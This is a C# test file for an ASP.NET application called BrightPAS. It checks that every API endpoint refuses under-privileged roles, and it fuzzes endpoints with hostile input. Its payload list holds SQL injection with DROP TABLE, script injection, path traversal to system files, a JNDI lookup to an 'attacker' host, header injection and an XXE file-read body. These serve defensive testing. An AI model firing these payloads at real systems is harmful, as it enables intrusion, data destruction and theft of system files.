using System.Collections;
using System.Diagnostics;
using System.Net;
using System.Net.Http.Json;
using System.Reflection;
using System.Security.Claims;
using System.Text;
using System.Text.Json;
using System.Text.RegularExpressions;
using Microsoft.AspNetCore.Authorization;
using Microsoft.AspNetCore.Http;
using Microsoft.AspNetCore.Http.Metadata;
using Microsoft.AspNetCore.Identity;
using Microsoft.AspNetCore.Mvc;
using Microsoft.AspNetCore.Routing;
using Microsoft.Extensions.DependencyInjection;
using BrightPAS.Identity;
using BrightPAS.Licensing;
using BrightPAS.Web.Licensing;

namespace BrightPAS.Web.Tests;

/// <summary>
/// 0.78.0 (ADR 0095): the attack robot, in-process. It plays a determined attacker against EVERY endpoint of every module:
/// each default role tries everything above its permissions, a user with every permission fuzzes every request with hostile input
/// (injection, script, path tricks, huge and extreme values, broken JSON), sign-in and session attacks, and denial of service.
/// It runs with the normal test suite, so every release is attacked before it ships.
/// </summary>
public partial class AttackTests(PasWebFactory factory) : IClassFixture<PasWebFactory>
{
    private const string Pw = "correct horse battery staple";
    private const string AllRole = "Attack robot (all permissions)";

    // ---------------------------------------------------------------- helpers

    private IReadOnlyList<RouteEndpoint> Endpoints()
    {
        using var _ = factory.CreateClient();
        return factory.Services.GetRequiredService<EndpointDataSource>().Endpoints.OfType<RouteEndpoint>().ToList();
    }

    private static string Route(RouteEndpoint e) => "/" + (e.RoutePattern.RawText ?? "").TrimStart('/');
    private static string[] Methods(RouteEndpoint e) => e.Metadata.GetMetadata<HttpMethodMetadata>()?.HttpMethods.ToArray() ?? ["GET"];
    private static bool IsPublic(RouteEndpoint e) => e.Metadata.GetMetadata<IAllowAnonymous>() is not null;
    private static List<string> Policies(RouteEndpoint e) => [.. e.Metadata.GetOrderedMetadata<IAuthorizeData>().Select(a => a.Policy).Where(p => p is not null).Select(p => p!)];

    private static string Fill(string route, Func<string, string>? text = null) => Regex.Replace(route, @"\{([^}:*?]+)(:[^}?]*)?\??\}", m =>
        m.Groups[2].Value.Contains("guid", StringComparison.Ordinal) ? Guid.NewGuid().ToString()
        : m.Groups[2].Value.Contains("int", StringComparison.Ordinal) || m.Groups[2].Value.Contains("long", StringComparison.Ordinal) ? "1"
        : text is null ? "zz" + Guid.NewGuid().ToString("N") : Uri.EscapeDataString(text(m.Groups[1].Value)));

    /// <summary>Endpoints a fuzzing user with every permission must not touch: they change settings shared by every test in this run
    /// (static regional formats, residency, MRN prefix, hospital clocks, languages, appearance), the licence, sign-in itself, or the database as a whole.
    /// They are still attacked by the role matrix, the anonymous test and the CSRF test.</summary>
    private static readonly string[] NotFuzzed =
    [
        "/api/auth", "/api/setup", "/api/admin/regional", "/api/admin/residency", "/api/admin/licence", "/api/admin/database", "/api/admin/hospitals",
        "/api/admin/languages", "/api/admin/appearance", "/api/admin/sso", "/api/admin/organisation", "/api/admin/modules", "/api/admin/users", "/api/admin/roles",
        "/api/admin/audit-forwarding", "/api/me", "/api/demo", "/api/admin/demo", "/api/records/downtime", "/api/admin/cluster",
    ];

    private IEnumerable<(string Method, string Route, RouteEndpoint E)> Api() =>
        Endpoints().Where(e => Route(e).StartsWith("/api/", StringComparison.Ordinal) && !Route(e).Contains("**", StringComparison.Ordinal))
            .SelectMany(e => Methods(e).Select(m => (m, Route(e), e)));

    private async Task LicenceEverythingAsync()
    {
        if (factory.Services.GetRequiredService<LicenceCache>().Status.AccessTo("reminders") == ModuleAccess.Full) return;
        await using var scope = factory.Services.CreateAsyncScope();
        var svc = scope.ServiceProvider.GetRequiredService<LicensingService>();
        var pem = File.ReadAllText(Path.Combine(AppContext.BaseDirectory, "../../../../../licensing/dev/vendor-private-key.DEVELOPMENT-ONLY.pem"));
        using var key = System.Security.Cryptography.ECDsa.Create();
        key.ImportFromPem(pem);
        var text = LicenceCodec.Sign(new LicenceDocument
        {
            LicenceId = "BP-ATK-" + Guid.NewGuid().ToString("N")[..6],
            Customer = "Test",
            Edition = "Sandbox",
            IssuedAt = DateTimeOffset.UtcNow,
            ExpiresOn = new DateOnly(2030, 1, 1),
            InstallationCode = svc.InstallationCode(await svc.StateAsync()),
            Modules = ["*"],
            GraceDays = 0,
        }, key);
        var r = await svc.InstallAsync(text, "admin", null);
        Assert.True(r.Ok, r.Error);
    }

    private async Task<HttpClient> SignInAsync(string userName, string role)
    {
        await using (var scope = factory.Services.CreateAsyncScope())
        {
            var users = scope.ServiceProvider.GetRequiredService<UserManager<PasUser>>();
            var roles = scope.ServiceProvider.GetRequiredService<RoleManager<PasRole>>();
            if (role == AllRole && await roles.FindByNameAsync(AllRole) is null)
            {
                var r = new PasRole { Name = AllRole, Description = "Test only" };
                Assert.True((await roles.CreateAsync(r)).Succeeded);
                foreach (var p in Permissions.All) await roles.AddClaimAsync(r, new Claim(Permissions.ClaimType, p));
            }
            if (await users.FindByNameAsync(userName) is null)
            {
                var u = new PasUser { UserName = userName, DisplayName = userName };
                Assert.True((await users.CreateAsync(u, Pw)).Succeeded);
                await users.AddToRoleAsync(u, role);
            }
        }
        var c = Client();
        await c.PostAsJsonAsync("/api/auth/login", new { userName, password = Pw });
        var begin = await (await c.PostAsJsonAsync("/api/auth/enrol/begin", new { })).Json();
        var done = await (await c.PostAsJsonAsync("/api/auth/enrol/complete", new { code = TestAuthenticator.Code(begin.GetProperty("sharedKey").GetString()!) })).Json();
        Assert.Equal("done", done.GetProperty("next").GetString());
        return c;
    }

    private static int _ip = 10;

    /// <summary>A browser at its own network address, so sign-in limits per address don't stop the robot signing in as every role.</summary>
    private HttpClient Client(string? ip = null)
    {
        var address = IPAddress.Parse(ip ?? $"10.78.{Interlocked.Increment(ref _ip) / 250}.{_ip % 250 + 1}");
        _ = factory.Server; // starts the app
        var handler = new Microsoft.AspNetCore.Mvc.Testing.Handlers.CookieContainerHandler { InnerHandler = factory.Server.CreateHandler(ctx => ctx.Connection.RemoteIpAddress = address) };
        var c = new HttpClient(handler) { BaseAddress = new Uri("https://localhost"), Timeout = TimeSpan.FromSeconds(60) };
        c.DefaultRequestHeaders.Add("X-BrightPAS-Request", "1");
        return c;
    }

    // ---------------------------------------------------------------- every role against everything above it

    [SqlServerFact]
    public async Task Every_role_is_refused_everything_above_its_permissions()
    {
        await LicenceEverythingAsync();
        var problems = new List<string>();
        var i = 0;
        foreach (var (role, def) in DefaultRoles.Definitions)
        {
            if (Permissions.All.All(def.Permissions.Contains)) continue; // the administrator role holds everything
            using var c = await SignInAsync($"atk.role{i++}", role);
            foreach (var (method, route, e) in Api().Where(p => !IsPublic(p.E)))
            {
                var policies = Policies(e);
                if (policies.Count == 0 || policies.All(p => p.Split('|').Any(def.Permissions.Contains))) continue;
                using var req = new HttpRequestMessage(new HttpMethod(method), Fill(route)) { Content = method == "GET" ? null : new StringContent("{}", Encoding.UTF8, "application/json") };
                var res = await c.SendAsync(req);
                if (res.StatusCode != HttpStatusCode.Forbidden) problems.Add($"{role}: {method} {route} -> {(int)res.StatusCode}");
            }
        }
        Assert.True(problems.Count == 0, "A role reached something above its permissions:\n" + string.Join("\n", problems.Take(80)));
    }

    // ---------------------------------------------------------------- fuzzing

    private static readonly string[] Nasty =
    [
        "' OR 1=1; DROP TABLE core.Settings;-- ",
        "<script>alert('pas-xss')</script><img src=x onerror=alert(1)>",
        "../../../../windows/win.ini%00..\\..\\boot.ini",
        new string('A', 100_000),
        "{{7*7}}${jndi:ldap://attacker/a}\r\nSet-Cookie: pwned=1\u202Egnp.exe😀",
        "",
    ];

    private static readonly object[] Numbers = [int.MaxValue, -1, 0, int.MinValue, long.MaxValue, 1];
    private static readonly object[] Decimals = [79228162514264337593543950335m, -1m, 0m, -79228162514264337593543950335m, 1e-28m, 0.5m];
    private static readonly string[] Dates = ["0001-01-01", "9999-12-31", "2026-02-29", "1900-01-01", "2026-13-45", ""];
    private static readonly string[] Times = ["0001-01-01T00:00:00Z", "9999-12-31T23:59:59Z", "2026-09-27T02:30:00+12:00", "1900-01-01T00:00:00Z", "not a time", ""];

    private static object? Value(Type t, int v, int depth)
    {
        t = Nullable.GetUnderlyingType(t) ?? t;
        if (t == typeof(string)) return Nasty[v];
        if (t == typeof(bool)) return v % 2 == 0;
        if (t == typeof(Guid)) return v == 1 ? Guid.Empty : Guid.NewGuid();
        if (t == typeof(int) || t == typeof(short) || t == typeof(byte)) return v == 4 ? int.MaxValue : Numbers[v];
        if (t == typeof(long)) return Numbers[v];
        if (t == typeof(decimal) || t == typeof(double) || t == typeof(float)) return Decimals[v];
        if (t == typeof(DateOnly)) return Dates[v];
        if (t == typeof(DateTime) || t == typeof(DateTimeOffset)) return Times[v];
        if (t == typeof(TimeOnly) || t == typeof(TimeSpan)) return v % 2 == 0 ? "99:99" : "23:59:59.9999999";
        if (t.IsEnum) return v % 2 == 0 ? "NotAValue" : 9999;
        if (t == typeof(JsonElement) || t == typeof(object)) return new Dictionary<string, object?> { ["x"] = Nasty[v] };
        if (depth > 3) return null;
        if (t.IsArray) return new[] { Value(t.GetElementType()!, v, depth + 1), Value(t.GetElementType()!, v, depth + 1) };
        if (t.IsGenericType && typeof(IDictionary).IsAssignableFrom(t)) return new Dictionary<string, object?> { [Nasty[v].Length > 200 ? "k" : Nasty[v] + "k"] = Value(t.GetGenericArguments()[1], v, depth + 1) };
        if (t.IsGenericType && typeof(IEnumerable).IsAssignableFrom(t)) return new[] { Value(t.GetGenericArguments()[0], v, depth + 1), Value(t.GetGenericArguments()[0], v, depth + 1) };
        if (t.IsClass || t.IsValueType) return Shape(t, v, depth + 1);
        return null;
    }

    private static Dictionary<string, object?> Shape(Type t, int v, int depth)
    {
        var d = new Dictionary<string, object?>();
        foreach (var p in t.GetProperties(BindingFlags.Public | BindingFlags.Instance).Where(p => p.GetIndexParameters().Length == 0))
            d[JsonNamingPolicy.CamelCase.ConvertName(p.Name)] = Value(p.PropertyType, v, depth);
        return d;
    }

    private static IEnumerable<HttpContent> Bodies(RouteEndpoint e)
    {
        StringContent Json(string s) => new(s, Encoding.UTF8, "application/json");
        yield return Json("{");
        yield return Json("[]");
        yield return Json("\"just a string\"");
        yield return Json(new string('[', 3000) + new string(']', 3000));
        yield return Json("{\"a\":" + new string('9', 5000) + "}");
        yield return new StringContent("<?xml version=\"1.0\"?><!DOCTYPE x [<!ENTITY e SYSTEM \"file:///c:/windows/win.ini\">]><x>&e;</x>", Encoding.UTF8, "application/xml");
        var type = e.Metadata.GetMetadata<IAcceptsMetadata>()?.RequestType;
        if (type is not null && type != typeof(object))
            for (var v = 0; v < Nasty.Length; v++)
                yield return Json(JsonSerializer.Serialize(Value(type, v, 0)));
    }

    private static readonly Regex Leak = LeakRx();
    [GeneratedRegex(@"\s+at BrightPAS\.|\s+at Microsoft\.|SqlException|DbUpdateException|NullReferenceException|InvalidOperationException|Exception:|Server=localhost|Password=|stack ?trace", RegexOptions.IgnoreCase)]
    private static partial Regex LeakRx();

    private static async Task<string?> JudgeAsync(string what, HttpResponseMessage res, TimeSpan took)
    {
        var body = await res.Content.ReadAsStringAsync();
        if ((int)res.StatusCode >= 500) return $"{what} -> {(int)res.StatusCode} (server error on hostile input)";
        if (Leak.IsMatch(body) && !what.Contains("/api/admin/logs", StringComparison.Ordinal)) return $"{what} -> leaked internals: {Leak.Match(body).Value}";
        var type = res.Content.Headers.ContentType?.MediaType ?? "";
        if (type.Contains("html", StringComparison.Ordinal) && body.Contains("<script>alert('pas-xss')", StringComparison.Ordinal)) return $"{what} -> reflected script in HTML";
        if (res.Headers.TryGetValues("Set-Cookie", out var cookies) && cookies.Any(c => c.StartsWith("pwned", StringComparison.Ordinal))) return $"{what} -> header injection";
        if (took > TimeSpan.FromSeconds(20)) return $"{what} -> took {took.TotalSeconds:0} s (denial of service)";
        return null;
    }

    [SqlServerFact]
    public async Task Every_endpoint_survives_hostile_input_without_breaking_or_leaking()
    {
        await LicenceEverythingAsync();
        using var c = await SignInAsync("atk.fuzz", AllRole);
        var problems = new List<string>();
        var sent = 0;
        foreach (var (method, route, e) in Api().Where(p => !NotFuzzed.Any(n => p.Route.StartsWith(n, StringComparison.OrdinalIgnoreCase))))
        {
            // Route values: injection, traversal and script in every text segment.
            foreach (var n in new[] { Nasty[0], Nasty[1], Nasty[2] })
            {
                var url = Fill(route, _ => n);
                if (url.Length > 2000) continue;
                using var req = new HttpRequestMessage(new HttpMethod(method), url) { Content = method == "GET" ? null : new StringContent("{}", Encoding.UTF8, "application/json") };
                var sw = Stopwatch.StartNew();
                using var res = await c.SendAsync(req);
                sent++;
                if (await JudgeAsync($"{method} {route} [route={n[..Math.Min(12, n.Length)]}]", res, sw.Elapsed) is { } p) problems.Add(p);
            }
            // Query values: every simple parameter the endpoint reads from the address.
            var query = e.Metadata.OfType<IParameterBindingMetadata>()
                .Where(b => !e.RoutePattern.Parameters.Any(r => string.Equals(r.Name, b.Name, StringComparison.OrdinalIgnoreCase))
                            && (b.HasTryParse || b.ParameterInfo.ParameterType == typeof(string)) && b.ParameterInfo.GetCustomAttribute<FromBodyAttribute>() is null)
                .Select(b => b.Name).ToList();
            if (query.Count > 0)
                for (var v = 0; v < Nasty.Length; v++)
                {
                    var qs = string.Join("&", query.Select(q => q + "=" + Uri.EscapeDataString(v == 3 ? new string('9', 1500) : v == 4 ? "-99999999999999999999" : Nasty[v])));
                    using var req = new HttpRequestMessage(new HttpMethod(method), Fill(route) + "?" + qs) { Content = method == "GET" ? null : new StringContent("{}", Encoding.UTF8, "application/json") };
                    var sw = Stopwatch.StartNew();
                    using var res = await c.SendAsync(req);
                    sent++;
                    if (await JudgeAsync($"{method} {route} [query {v}]", res, sw.Elapsed) is { } p) problems.Add(p);
                }
            // Bodies: broken JSON, deep nesting, huge numbers, XML entities, then the real shape filled with hostile values.
            if (method is "POST" or "PUT" or "PATCH")
            {
                var b = 0;
                foreach (var body in Bodies(e))
                {
                    using var req = new HttpRequestMessage(new HttpMethod(method), Fill(route)) { Content = body };
                    var sw = Stopwatch.StartNew();
                    using var res = await c.SendAsync(req);
                    sent++;
                    if (await JudgeAsync($"{method} {route} [body {b++}]", res, sw.Elapsed) is { } p) problems.Add(p);
                }
            }
        }
        Assert.True(sent > 2000, $"Only {sent} hostile requests were sent – the fuzzer is not seeing the app.");
        Assert.True(problems.Count == 0, $"{problems.Count} problems from {sent} hostile requests:\n" + string.Join("\n", problems.Distinct().Take(150)));
    }
}
